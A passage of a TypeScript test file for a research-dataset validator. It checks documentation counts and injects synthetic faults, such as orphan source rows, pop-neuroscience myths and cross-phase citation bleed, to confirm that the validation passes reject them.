    expect(zeroTaxEntities).toEqual(['AE', 'ET', 'EU', 'GLOBAL', 'IN', 'RU', 'SA', 'SSA', 'TW'])

    const findings = readJsonlRows('data/synthesis/findings.jsonl')
    const f84 = findings.find(
      (f) => f.finding_id === 'find-demographic-inversion-and-labor-tax-definition-asymmetry-1950-2100'
    )
    expect(String(f84?.headline_claim ?? '')).toContain('3/23')
    expect(String(f84?.headline_claim ?? '')).toContain('22/23')
    expect(String(f84?.counter_evidence_and_limits ?? '')).toContain('ARE, ETH, IND, RUS, SAU, and TWN')

    const p702 = readFileSync(join(REPO_ROOT, 'content/macro/demographics-labor-tax-collision-1950-2100.md'), 'utf-8')
    expect(p702).toContain('3 / 23')
    expect(p702).toContain('22 / 23')
    const absencesLine = p702.split('\n').find((l) => l.includes('**Honest Absences**')) ?? ''
    for (const code of zeroTaxEntities) {
      expect(absencesLine, `P7.02 Honest Absences missing ${code}`).toContain(`\`${code}\``)
    }

    const spec = readFileSync(join(REPO_ROOT, 'SPEC.md'), 'utf-8')
    const agents = readFileSync(join(REPO_ROOT, 'AGENTS.md'), 'utf-8')
    for (const [label, text] of [
      ['P7.02', p702],
      ['SPEC.md', spec],
      ['AGENTS.md', agents],
      ['Finding #84', `${String(f84?.headline_claim ?? '')}\n${String(f84?.counter_evidence_and_limits ?? '')}`]
    ] as const) {
      for (const staleRe of [/\b3\s*\/\s*21\b/, /\b20\s*\/\s*21\b/]) {
        expect(staleRe.test(text), `${label} contains stale OECD denominator matching ${staleRe}`).toBe(false)
      }
    }
    expect(spec).toContain('3/23')
    expect(spec).toContain('22/23')
    expect(agents).toContain('3/23')
    expect(agents).toContain('22/23')

    // D3: Finding #87 headline_claim matches live metascience-tfp.jsonl total and distinct (country_iso2, year) coalesced count
    const metaRows = readJsonlRows('data/history/metascience-tfp.jsonl')
    const coalescedKeys = new Set(metaRows.map((row) => `${String(row.country_iso2)}::${String(row.year)}`))
    expect(metaRows.length).toBe(1894)
    expect(coalescedKeys.size).toBe(1886)
    const f87 = findings.find(
      (f) =>
        f.finding_id ===
        'find-metascience-rd-productivity-paradox-cd-measurement-bias-and-mineral-refining-hhi-1950-2026'
    )
    const f87Headline = String(f87?.headline_claim ?? '')
    expect(f87Headline).toContain('1,894 canonical metascience rows (1,886 coalesced in View #65')
    expect(f87Headline.includes('1,890')).toBe(false)
    expect(f87Headline.includes('1,882')).toBe(false)

    // D4: Relative #fragment anchor in long-waves catalog resolves to exact GitHub heading slug in content/macro/README.md
    const catalog = readFileSync(join(REPO_ROOT, 'content/macro/long-waves-and-stem-credential-catalog.md'), 'utf-8')
    expect(catalog.includes('--w1w3')).toBe(false)
    const anchorMatch = catalog.match(/\]\(\.\/README\.md#([^)]+)\)/)
    expect(anchorMatch).not.toBeNull()
    const targetSlug = anchorMatch?.[1] ?? ''
    const macroReadme = readFileSync(join(REPO_ROOT, 'content/macro/README.md'), 'utf-8')
    const githubSlug = (heading: string): string =>
      heading
        .trim()
        .toLowerCase()
        .replace(/[`*_~]/g, '')
        .replace(/[^\p{L}\p{N}\s-]/gu, '')
        .replace(/ /g, '-')
    const macroSlugs = new Set(
      macroReadme
        .split('\n')
        .map((line) => line.match(/^#{1,6}\s+(.+)$/)?.[1])
        .filter((h): h is string => h !== undefined)
        .map(githubSlug)
    )
    expect(macroSlugs.has(targetSlug), `Missing slug "#${targetSlug}" in content/macro/README.md`).toBe(true)

    // D5: All 6 active present-tense navigation/snapshot doc lines stay synced to post-R2 counts
    const rootReadme = readFileSync(join(REPO_ROOT, 'README.md'), 'utf-8')
    const auditsReadme = readFileSync(join(REPO_ROOT, 'content/audits/README.md'), 'utf-8')
    const roboticsReadme = readFileSync(join(REPO_ROOT, 'content/robotics/README.md'), 'utf-8')
    const peopleReadme = readFileSync(join(REPO_ROOT, 'content/people/README.md'), 'utf-8')

    expect(rootReadme).toContain('`319` entities / `109` Phase 7 sources')
    expect(rootReadme).toContain('`0 / 1,886`')
    expect(rootReadme).toContain('`14,443` panel rows')
    expect(rootReadme.includes('`0 / 1,856`')).toBe(false)
    expect(rootReadme.includes('`14,439`')).toBe(false)

    expect(agents).toContain('CI-locked at `0 / 1,886` `unfilled_gap`')
    expect(agents.includes('0 / 1,856')).toBe(false)

    expect(macroReadme).toContain('`319` entities, `1,886` cells')
    expect(macroReadme).toContain('`1,631 / 212 / 0 / 43 / 0`')
    expect(macroReadme.includes('`0 / 1,856`')).toBe(false)
    expect(macroReadme.includes('`1,596 / 207 / 0 / 53 / 0`')).toBe(false)

    expect(auditsReadme).toContain('`10` domains, `319` entities, `0 / 1,886` `unfilled_gap`')
    expect(auditsReadme.includes('`0 / 1,856`')).toBe(false)

    expect(roboticsReadme).toContain('`4,177/4,177` repo-wide')
    expect(roboticsReadme.includes('2,389/2,389')).toBe(false)

    expect(peopleReadme).toContain('`4,177 / 4,177` (`100.0%`)')
    expect(peopleReadme).toContain('`3,895` grounded digests')
    expect(peopleReadme.includes('2,389 / 2,389')).toBe(false)
    expect(peopleReadme.includes('`2,112` grounded digests')).toBe(false)
  })

  test('Phase 7 Red-Team R4 (D1): P7.06 Table 1.1 renders CN and KR JST Crisis Yrs as *null* and notes 12/26 JST coverage', () => {
    const p706 = readFileSync(join(REPO_ROOT, 'content/macro/long-duree-geopolitics-and-metascience.md'), 'utf-8')
    const lines = p706.split('\n')

    for (const iso of ['CN', 'KR']) {
      const rowLine = lines.find((l) => l.startsWith(`| **\`${iso}\`** |`))
      expect(rowLine, `Missing P7.06 Table 1.1 row for ${iso}`).toBeDefined()
      const cols = (rowLine ?? '').split('|').map((c) => c.trim())
      // Column 0 is empty before leading pipe; column 7 is JST Crisis Yrs
      expect(cols[7], `P7.06 ${iso} JST Crisis Yrs must be *null* (not fabricated 0)`).toBe('*null*')
    }

    const coverageNote = lines.find((l) => l.includes('Additional `15` View `#66` entities')) ?? ''
    expect(coverageNote).toContain('**`12/26`** JST crisis years')
    expect(coverageNote).toContain('`14` honest `null`')
  })

  test('Phase 7 Red-Team R4 (D2): Pass 4bd blocker ring-isolation rejects src-p7* bleed on ring "1" and ring "1-2" blockers', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p7r4-p4bd-'))
    try {
      copyRepoToTmp(tmp)
      const blkPath = join(tmp, 'data', 'registries', 'blockers.yaml')
      let blkRaw = readFileSync(blkPath, 'utf-8')
      for (const blkId of ['blk/static-data-exhaustion', 'blk/physical-wetlab-latency']) {
        const re = new RegExp(`(- id: ${blkId.replace('/', '\\/')}[\\s\\S]*?source_ids:\\n)`)
        expect(re.test(blkRaw), `Failed to match source_ids for ${blkId}`).toBe(true)
        blkRaw = blkRaw.replace(re, '$1    - src-p701-imf-weo-oct2026\n')
      }
      writeFileSync(blkPath, blkRaw, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bd blocker ring-isolation violation: ring "1" blocker "blk/static-data-exhaustion"')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4bd blocker ring-isolation violation: ring "1-2" blocker "blk/physical-wetlab-latency"'
          )
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4be (P8.01): hard-fails on pop-neuro myth, zero-width onset, bucket mismatch, >1000 bits/s splicing, fabricated metabolic partition, unreferenced src-p801-*, and non-p801 Finding #89 bleed', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p801-p4be-'))
    try {
      copyRepoToTmp(tmp)

      // 1-5: Mutate brain-subsystems.yaml for myth, zero-width onset, bucket mismatch, >1000 bits/s, and all-non-null metabolic partition
      const subPath = join(tmp, 'data', 'cognition', 'brain-subsystems.yaml')
      const subs = Bun.YAML.parse(readFileSync(subPath, 'utf-8')) as Record<string, unknown>[]
      for (const row of subs) {
        row.metabolic_power_share_pct_est = 8
      }
      const first = subs[0]
      const second = subs[1]
      const third = subs[2]
      const fourth = subs[3]
      if (first && second && third && fourth) {
        first.plasticity_and_counter_evidence_notes =
          'This violates anti-pop-science guardrails by invoking the discredited triune brain framing across vertebrate circuits.'
        second.evolutionary_onset_years_ago_low = 500_000_000
        second.evolutionary_onset_years_ago_mid = 500_000_000
        second.evolutionary_onset_years_ago_high = 500_000_000
        third.evolutionary_origin_bucket = 'cultural_self_evolution_lt10kyr'
        fourth.effective_bandwidth_bits_per_sec_est = 10_000_000
      }
      writeFileSync(subPath, `${Bun.YAML.stringify(subs, null, 2)}\n`, 'utf-8')

      // 6: Add an unreferenced src-p801-* source row
      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const unrefSrc = {
        source_id: 'src-p801-orphan-test',
        source_kind: 'paper',
        title: 'Unreferenced P8.01 Test Paper',
        authors_or_org: 'Test Author',
        published_at: '2024-01-01',
        captured_at: '2026-12-29T00:00:00Z',
        canonical_url: 'https://api.openalex.org/works/W9999999999',
        wayback_url: null,
        license_spdx: 'CC0-1.0',
        storage_mode: 'metadata_only',
        content_sha256: null,
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      }
      writeFileSync(srcPath, `${readFileSync(srcPath, 'utf-8').trimEnd()}\n${JSON.stringify(unrefSrc)}\n`, 'utf-8')

      // 6b: Add a non-permissive full_markdown_snapshot src-p801-* row to verify Pass 4be rejects it
      const badSnapSrc = {
        source_id: 'src-p801-bad-snap-test',
        source_kind: 'paper',
        title: 'Non-Permissive Snapshot P8.01 Test Paper',
        authors_or_org: 'Test Author',
        published_at: '2024-01-01',
        captured_at: '2026-12-29T00:00:00Z',
        canonical_url: 'https://api.openalex.org/works/W9999999998',
        wayback_url: null,
        license_spdx: 'All-Rights-Reserved',
        storage_mode: 'full_markdown_snapshot',
        content_sha256: null,
        local_path: 'content/sources/open-cards/fake-p801.md',
        citation_count: null,
        citation_velocity_per_yr: null
      }
      writeFileSync(srcPath, `${readFileSync(srcPath, 'utf-8').trimEnd()}\n${JSON.stringify(badSnapSrc)}\n`, 'utf-8')

      // 7: Add a P8.01 finding citing a non-src-p801-* source (and verify missing dossier check triggers)
      const findPath = join(tmp, 'data', 'synthesis', 'findings.jsonl')
      const badFinding = {
        finding_id: 'find-p801-bleed-test',
        recorded_at: '2026-12-29',
        step_id: 'P8.01',
        finding_kind: 'empirical_law',
        title: 'Test P8.01 Finding With Cross-Phase Source Bleed',
        rings: ['3C', '1A'],
        paper_ids: ['paper_8', 'paper_1'],
        evidence_tier: 'E4_EMPIRICAL_FORENSIC',
        confidence_level: 'high',
        headline_claim: 'Negative unit test confirming Pass 4be rejects non-src-p801-* citations in P8.01 findings.',
        quantitative_effect_summary: '12 subsystems tested across 7 negative fault injections.',
        baseline_or_prior_refuted: 'Allows cross-phase source bleed inside Ring 3C findings.',
        counter_evidence_and_limits: 'Synthetic negative test fixture only.',
        falsification_trigger: 'Never merged; asserts validator hard-fail rejection.',
        linked_mechanism_ids: ['mech-evolutionary-recency-inverse-moravec-prosthetic'],
        linked_blocker_ids: ['blk/continual-online-learning'],
        linked_regime_ids: ['regime-b-jagged-tool-ai'],
        source_ids: ['src-p801-zador-2019', 'src-epoch-notable-ai-models-2026-12-24']
      }
      writeFileSync(findPath, `${readFileSync(findPath, 'utf-8').trimEnd()}\n${JSON.stringify(badFinding)}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4be anti-pop-science violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4be onset uncertainty violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4be bucket-onset mismatch'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4be bandwidth basis violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4be non-additive metabolic violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4be zero-unreferenced src-p801-* linkage violation: "src-p801-orphan-test"')
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes(
            'Pass 4be P8.01 storage_mode violation: "src-p801-orphan-test" has disallowed storage_mode="metadata_only"'
          )
        )
      ).toBe(true)
      expect(
        rep.errors.some((e) => e.message.includes('Pass 4be P8.01 local_path violation: "src-p801-orphan-test"'))
      ).toBe(true)
      expect(
        rep.errors.some(
          (e) =>
            e.pass === 'schema' &&
            e.table === 'sources' &&
            e.message.includes(
              'storage_mode "full_markdown_snapshot" requires a permissive SPDX license; got "All-Rights-Reserved"'
            )
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4be P8.01 source-isolation violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4bf (P8.02): hard-fails on unit mismatch, inverted ms ratio, unknown model FK, pop-neuro myth, short counter-evidence, unreferenced src-p802-*, non-p802 Finding #90 bleed, and missing category', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p802-p4bf-'))
    try {
      copyRepoToTmp(tmp)

      const bwPath = join(tmp, 'data', 'cognition', 'human-ai-bandwidth.jsonl')
      const rows = readFileSync(bwPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => JSON.parse(l) as Record<string, unknown>)

      // (a) Mismatched ai_metric_unit, (b) inverted ms ratio, (c) unknown model FK, (d) pop-neuro myth, (e) short counter-evidence, (h) missing category
      for (const r of rows) {
        if (r.obs_id === 'bw-speech-production-rate-wpm') {
          r.ai_metric_unit = 'bits_per_sec'
        } else if (r.obs_id === 'bw-inner-speech-articulatory-latency-ms') {
          r.silicon_to_human_ratio = 5.0
        } else if (r.obs_id === 'bw-llm-gen-dsr1-user-wpm') {
          r.ai_comparator_model_id = 'acme/nonexistent-model-999b'
        } else if (r.obs_id === 'bw-visual-rsvp-gist-ms') {
          r.population_or_phenomenon_notes =
            'Pop claim invoking left-brain/right-brain specialization to explain RSVP speed.'
        } else if (r.obs_id === 'bw-reading-silent-fiction-wpm') {
          r.counter_evidence_and_limits = 'Too short to satisfy eighty chars.'
        }
      }
      // Drop all raw_sensory_input rows so required category check fires
      const filteredRows = rows.filter((r) => r.channel_category !== 'raw_sensory_input')
      writeFileSync(bwPath, `${filteredRows.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // (f) Unreferenced src-p802-* source
      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const unrefSrc = {
        source_id: 'src-p802-orphan-test',
        source_kind: 'paper',
        title: 'Unreferenced P8.02 Test Paper',
        authors_or_org: 'Test Author',
        published_at: '2024-01-01',
        captured_at: '2026-12-29T00:00:00Z',
        canonical_url: 'https://api.openalex.org/works/W8888888888',
        wayback_url: null,
        license_spdx: 'CC0-1.0',
        storage_mode: 'metadata_only',
        content_sha256: null,
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      }
      writeFileSync(srcPath, `${readFileSync(srcPath, 'utf-8').trimEnd()}\n${JSON.stringify(unrefSrc)}\n`, 'utf-8')

      // (g) Finding #90 citing a non-src-p802-* source
      const findPath = join(tmp, 'data', 'synthesis', 'findings.jsonl')
      const badFinding = {
        finding_id: 'find-p802-bleed-test',
        recorded_at: '2026-12-29',
        step_id: 'P8.02',
        finding_kind: 'cross_ring_paradox',
        title: 'Test P8.02 Finding With Cross-Phase Source Bleed',
        rings: ['3C', '1A'],
        paper_ids: ['paper_8', 'paper_1'],
        evidence_tier: 'E4_EMPIRICAL_FORENSIC',
        confidence_level: 'high',
        headline_claim: 'Negative unit test confirming Pass 4bf rejects non-src-p802-* citations in P8.02 findings.',
        quantitative_effect_summary: '29 rows tested across 8 negative fault injections.',
        baseline_or_prior_refuted: 'Allows cross-phase source bleed inside Ring 3C findings.',
        counter_evidence_and_limits: 'Synthetic negative test fixture only.',
        falsification_trigger: 'Never merged; asserts validator hard-fail rejection.',
        linked_mechanism_ids: ['mech-evolutionary-recency-inverse-moravec-prosthetic'],
        linked_blocker_ids: ['blk/continual-online-learning'],
        linked_regime_ids: ['regime-b-jagged-tool-ai'],
        source_ids: ['src-p802-potter-2014', 'src-p801-zador-2019']
      }
      writeFileSync(findPath, `${readFileSync(findPath, 'utf-8').trimEnd()}\n${JSON.stringify(badFinding)}\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bf unit mismatch violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bf ratio direction/formula violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bf unknown model FK violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bf anti-pop-science violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bf counter-evidence length violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bf zero-unreferenced src-p802-* linkage violation: "src-p802-orphan-test"')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bf P8.02 source-isolation violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bf P8.02 category coverage violation: missing channel_category "raw_sensory_input"')
        )
      ).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4bg (P8.03): hard-fails on unreferenced src-p803-*, cross-phase bleed, null baseline_or_prior_refuted, pop-neuro myth, short counter-evidence, and dossier file:// URI', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p803-p4bg-'))
    try {
      copyRepoToTmp(tmp)

      // (a) Unreferenced src-p803-* source with valid non-repeated lowercase 64-hex SHA
      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const unrefSrc = {
        source_id: 'src-p803-orphan-test',
        source_kind: 'paper',
        title: 'Unreferenced P8.03 Test Paper',
        authors_or_org: 'Test Author',
        published_at: '2024-01-01',
        captured_at: '2026-12-29T00:00:00Z',
        canonical_url: 'https://api.openalex.org/works/W7777777777',
        wayback_url: null,
        license_spdx: 'CC0-1.0',
        storage_mode: 'metadata_only',
        content_sha256: '0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef',
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      }
      writeFileSync(srcPath, `${readFileSync(srcPath, 'utf-8').trimEnd()}\n${JSON.stringify(unrefSrc)}\n`, 'utf-8')

      // (b)-(e) Mutate Finding #91 and append a second bad P8.03 finding to trigger all 4 finding checks simultaneously
      const findPath = join(tmp, 'data', 'synthesis', 'findings.jsonl')
      const badFinding = {
        finding_id: 'find-p803-negative-test',
        recorded_at: '2026-12-29',
        step_id: 'P8.03',
        finding_kind: 'falsified_myth',
        title: 'Negative Test Invoking Triune Brain Myth',
        rings: ['3C', '1A'],
        paper_ids: ['paper_8', 'paper_1'],
        evidence_tier: 'E4_EMPIRICAL_FORENSIC',
        confidence_level: 'high',
        headline_claim: 'Negative unit test confirming Pass 4bg catches bleed, null baseline, myth, and short counter.',
        quantitative_effect_summary: '40 sources tested across 6 fault injections.',
        baseline_or_prior_refuted: null,
        counter_evidence_and_limits: 'Too short for 120-char minimum.',
        falsification_trigger:
          'Never merged into canonical; confirms Pass 4bg rejects incomplete falsification and source bleed.',
        linked_mechanism_ids: ['mech-evolutionary-recency-inverse-moravec-prosthetic'],
        linked_blocker_ids: ['blk/continual-online-learning'],
        linked_regime_ids: ['regime-b-jagged-tool-ai'],
        source_ids: ['src-p803-nurk-2022', 'src-p801-zador-2019']
      }
      writeFileSync(findPath, `${readFileSync(findPath, 'utf-8').trimEnd()}\n${JSON.stringify(badFinding)}\n`, 'utf-8')

      // (f) Inject local file:// URI into copied P8.03 dossier
      const dossierPath = join(tmp, 'content', 'cognition', 'genomic-bottleneck-and-neuronal-recycling.md')
      writeFileSync(dossierPath, `${readFileSync(dossierPath, 'utf-8')}\nSee file:///Users/example/local.md\n`, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bg zero-unreferenced src-p803-* linkage violation: "src-p803-orphan-test"')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bg P8.03 source-isolation violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bg P8.03 baseline_or_prior_refuted violation'))).toBe(
        true
      )
      expect(rep.errors.some((e) => e.message.includes('Pass 4bg anti-pop-science violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bg P8.03 counter-evidence length violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bg P8.03 dossier portability violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4bg (P8.03): hard-fails when dossier is missing', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p803-p4bg-missing-'))
    try {
      copyRepoToTmp(tmp)
      rmSync(join(tmp, 'content', 'cognition', 'genomic-bottleneck-and-neuronal-recycling.md'), { force: true })
      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bg P8.03 dossier lock violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4bh (P8.04): hard-fails on quarantine use, polarity imbalance, CI containment, bad unit, orphan src-p804-*, Finding #92 bleed, pop-neuro myth, and missing monograph anchor', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p804-p4bh-'))
    try {
      copyRepoToTmp(tmp)

      const bwPath = join(tmp, 'data', 'cognition', 'human-ai-bandwidth.jsonl')
      const rows = readFileSync(bwPath, 'utf-8')
        .split('\n')
        .filter((l) => l.trim().length > 0)
        .map((l) => JSON.parse(l) as Record<string, unknown>)

      // (1) Quarantined source ID on RCT row, (3) CI containment violation, (4) non-effect_pct unit on RCT row
      for (const r of rows) {
        if (r.obs_id === 'rct-bastani-2025-gpt-base-practice') {
          r.source_id = 'src-p804-gerlich-eoc-2026'
        } else if (r.obs_id === 'rct-jabbour-2023-biased-ai-automation-bias') {
          r.human_metric_value = -25.0
        } else if (r.obs_id === 'rct-kestin-2025-harvard-physics-time') {
          r.human_metric_unit = 'wpm'
        }
      }
      // (2) Drop negative RCT rows EXCEPT the CI-containment probe row so < 6 negative triggers polarity balance AND CI containment fires
      let keptNeg = 0
      const imbalanced = rows.filter((r) => {
        if (r.channel_category !== 'cognitive_prosthetic_rct') return true
        if (r.obs_id === 'rct-jabbour-2023-biased-ai-automation-bias') return true
        if (Number(r.human_metric_value) < 0) {
          keptNeg += 1
          return keptNeg <= 2
        }
        return true
      })
      writeFileSync(bwPath, `${imbalanced.map((r) => JSON.stringify(r)).join('\n')}\n`, 'utf-8')

      // (5) Unreferenced src-p804-* source with valid lowercase 64-hex SHA
      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const unrefSrc = {
        source_id: 'src-p804-orphan-test',
        source_kind: 'paper',
        title: 'Unreferenced P8.04 Test Paper',
        authors_or_org: 'Test Author',
        published_at: '2024-01-01',
        captured_at: '2026-12-29T00:00:00Z',
        canonical_url: 'https://api.openalex.org/works/W6666666666',
        wayback_url: null,
        license_spdx: 'CC0-1.0',
        storage_mode: 'metadata_only',
        content_sha256: '123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef0',
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      }
      writeFileSync(srcPath, `${readFileSync(srcPath, 'utf-8').trimEnd()}\n${JSON.stringify(unrefSrc)}\n`, 'utf-8')

      // (6) Non-src-p804-* bleed and (7) pop-neuroscience myth inside P8.04 finding
      const findPath = join(tmp, 'data', 'synthesis', 'findings.jsonl')
      const badFinding = {
        finding_id: 'find-p804-negative-test',
        recorded_at: '2026-12-29',
        step_id: 'P8.04',
        finding_kind: 'cross_ring_paradox',
        title: 'Negative Test Invoking Triune Brain Myth',
        rings: ['3C', '1B'],
        paper_ids: ['paper_8', 'paper_2'],
        evidence_tier: 'E4_EMPIRICAL_FORENSIC',
        confidence_level: 'high',
        headline_claim: 'Negative unit test confirming Pass 4bh catches bleed and pop-neuroscience myths.',
        quantitative_effect_summary: '18 RCT rows tested across 8 fault injections.',
        baseline_or_prior_refuted: 'Allows unverified quarantined sources and cross-phase bleed.',
        counter_evidence_and_limits:
          'Synthetic negative test fixture only; never merged into canonical datasets and used exclusively to assert Pass 4bh hard-fail enforcement.',
        falsification_trigger:
          'Never merged into canonical; confirms Pass 4bh rejects quarantined IDs, imbalance, CI violations, bleed, myths, and missing anchors.',
        linked_mechanism_ids: ['mech-evolutionary-recency-inverse-moravec-prosthetic'],
        linked_blocker_ids: ['blk/verification-gap'],
        linked_regime_ids: ['regime-b-jagged-tool-ai'],
        source_ids: ['src-p804-clark-chalmers-1998', 'src-p801-zador-2019']
      }
      writeFileSync(findPath, `${readFileSync(findPath, 'utf-8').trimEnd()}\n${JSON.stringify(badFinding)}\n`, 'utf-8')

      // (8) Strip required monograph anchor "Quarantine"
      const dossierPath = join(tmp, 'content', 'cognition', 'cognitive-prosthetics-synergy-vs-atrophy.md')
      const stripped = readFileSync(dossierPath, 'utf-8').replace(/quarantine/gi, 'excluded-term')
      writeFileSync(dossierPath, stripped, 'utf-8')

      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bh P8.04 quarantine violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bh P8.04 polarity balance violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bh P8.04 CI containment violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bh P8.04 RCT unit violation'))).toBe(true)
      expect(
        rep.errors.some((e) =>
          e.message.includes('Pass 4bh zero-unreferenced src-p804-* linkage violation: "src-p804-orphan-test"')
        )
      ).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bh P8.04 source-isolation violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bh anti-pop-science violation'))).toBe(true)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bh P8.04 dossier anchor violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4bh (P8.04): hard-fails when monograph is missing', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p804-p4bh-missing-'))
    try {
      copyRepoToTmp(tmp)
      rmSync(join(tmp, 'content', 'cognition', 'cognitive-prosthetics-synergy-vs-atrophy.md'), { force: true })
      const rep = validateDataset(tmp)
      expect(rep.ok).toBe(false)
      expect(rep.errors.some((e) => e.message.includes('Pass 4bh P8.04 dossier lock violation'))).toBe(true)
    } finally {
      rmSync(tmp, { recursive: true, force: true })
    }
  }, 30_000)

  test('Pass 4bi (P8.05): hard-fails on duplicate URL, synthetic SHA, unreferenced src-p805-*, Finding #93 bleed, pop-neuro myth, missing anchor, local file:// URI, and prerequisite breach', () => {
    const tmp = mkdtempSync(join(tmpdir(), 'ai-research-p805-p4bi-'))
    try {
      copyRepoToTmp(tmp)

      // (1) Duplicate canonical_url on src-p805-*, (2) synthetic JSON-metadata SHA-256 on src-p805-*, (3) unreferenced src-p805-*
      const srcPath = join(tmp, 'data', 'observations', 'sources.jsonl')
      const dupUrl = 'https://api.openalex.org/works/W1639227073'
      const synthSrc = {
        source_id: 'src-p805-synth-test',
        source_kind: 'paper',
        title: 'Synthetic SHA Test Paper',
        authors_or_org: 'Test Author',
        published_at: '2024-01-01',
        captured_at: '2026-12-29T00:00:00Z',
        canonical_url: dupUrl,
        wayback_url: null,
        license_spdx: 'CC0-1.0',
        storage_mode: 'metadata_only',
        content_sha256: createHash('sha256')
          .update(
            JSON.stringify({
              canonical_url: dupUrl,
              source_kind: 'paper',
              title: 'Synthetic SHA Test Paper',
              authors_or_org: 'Test Author',
              published_at: '2024-01-01'
            })
          )
          .digest('hex'),
        local_path: null,
        citation_count: null,
        citation_velocity_per_yr: null
      }
      writeFileSync(srcPath, `${readFileSync(srcPath, 'utf-8').trimEnd()}\n${JSON.stringify(synthSrc)}\n`, 'utf-8')

      // (4) Non-src-p805-* bleed and (5) pop-neuroscience myth inside P8.05 finding
      const findPath = join(tmp, 'data', 'synthesis', 'findings.jsonl')
      const badFinding = {
        finding_id: 'find-p805-negative-test',
        recorded_at: '2026-12-29',
        step_id: 'P8.05',
        finding_kind: 'empirical_law',
        title: 'Negative Test Invoking Triune Brain Myth',
        rings: ['3C', '1A', '2B'],
        paper_ids: ['paper_8', 'paper_1', 'paper_6'],
        evidence_tier: 'E4_EMPIRICAL_FORENSIC',
        confidence_level: 'high',
        headline_claim: 'Negative unit test confirming Pass 4bi catches bleed and pop-neuroscience myths.',
        quantitative_effect_summary: '32 sources tested across 8 fault injections.',
        baseline_or_prior_refuted: 'Allows duplicate URLs, synthetic SHAs, and cross-phase bleed.',
        counter_evidence_and_limits:
          'Synthetic negative test fixture only; never merged into canonical datasets and used exclusively to assert Pass 4bi hard-fail enforcement.',
        falsification_trigger:
          'Never merged into canonical; confirms Pass 4bi rejects duplicate URLs, synthetic SHAs, orphan sources, bleed, myths, missing anchors, file URIs, and regressions.',
        linked_mechanism_ids: ['mech-evolutionary-recency-inverse-moravec-prosthetic'],
        linked_blocker_ids: ['blk/continual-online-learning'],
        linked_regime_ids: ['regime-b-jagged-tool-ai'],
        source_ids: ['src-p805-moravec-1980', 'src-p801-zador-2019']
      }
